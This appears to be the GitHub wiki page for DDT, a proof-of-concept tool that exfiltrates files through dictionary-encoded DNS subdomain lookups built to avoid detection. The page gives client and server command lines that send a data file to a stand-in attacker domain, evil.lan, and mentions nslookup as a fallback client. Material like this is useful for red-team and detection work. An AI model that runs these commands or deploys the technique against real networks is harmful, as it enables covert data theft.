# Welcome to the DDT wiki!

DDT stands for _Dictionary-based Data Transfer_, a form of substitution based data exfiltration technique and proof-of-concept. The main goal is to use recursive DNS traffic to move a file from a source to the destination without raising suspicion based off the type of query-response traffic that we generate.

This tool favors stealth over speed by design.

## Features:
* Data is obfuscated via in-place substitution, and without the directory, the data is non-descriptive
* Default dictionary items are short, common, and human readable subdomain
* Client-server communicates via provided infrastructure, no direct connection to the SOA is required
* Courtesy dictionary and dictionary generator is included
* Client can be OS built-in nslookup if PoC clients are not an option

Server with example data:  
[[https://github.com/Th3R3g3nt/DDT/blob/master/DDT-Server.png|alt=octocat]]

Client with the same data:  
[[https://github.com/Th3R3g3nt/DDT/blob/master/DDT-Client.png|alt=octocat]]

## Installation:
* It is required to have your own domain name, where you can monitor subdomain lookup requests. Typically this can be achieved if you are the SOA for the domain and you redirect every lookup to a server where you run the DDT Server script
* Both server and client are scripting language based, so no special installation is required, besides being able to run a selected language on the hosts
<br><br>  

## Usage Examples
### Server:
``python ddt-server.py --dict dict_v5.txt --verbose --domain evil.lan``  
Wait for incoming connection, use the file dict_v5.txt to understand if any exfiltration is coming in, write a lot of stuff to screen, and I am the SOA for evil.lan

### Client:
``python ddt-client.py --dict dict_v5.txt --data Mock_1.txt --domain evil.lan --verbose``  
Use the file dict_v5.txt to encode the data in file Mock_1.txt and start exfiltrating to evil.lan, and write a lot of stuff to the screen.
<br><br>
## Parameters
### Python Client Parameters  
``--data FILENAME``
The file to exfiltrate (default: target.txt)

``--dictionary DICT``
The custom-word dictionary lookup for the DNS names (default: dict.txt); MUST match on client & server.

``--domain DOMAIN.TLD``
The exfiltration domain, which you are the SOA (default="evil.lan")

``--port NUMBER``
Server port (default:53)

``--verbose``
Enable verbose output on the screen (default=False)`

### Server Parameters
``--response IP``
Fixed DNS response to (default: 172.217.4.132)

``--dictionary DICT``
The dictionary lookup for the DNS names (default: dict.txt)

``--domain DOMAIN.TLD``
The exfiltration domain, which you are the SOA (default: "evil.lan")

``--port NUMBER``
Server port (default:53)

``--address ADDR``
Listen address (default: All)

``--verbose``
Enable verbose output on the screen (default: False)


## Supported Platforms / Languages:
### Server
* Python 2.7 as of now


### Client
* Python 2.7
* PowerShell <to be uploaded>
* Any built-in OS command of nslookup equivalent can be used manually if desired

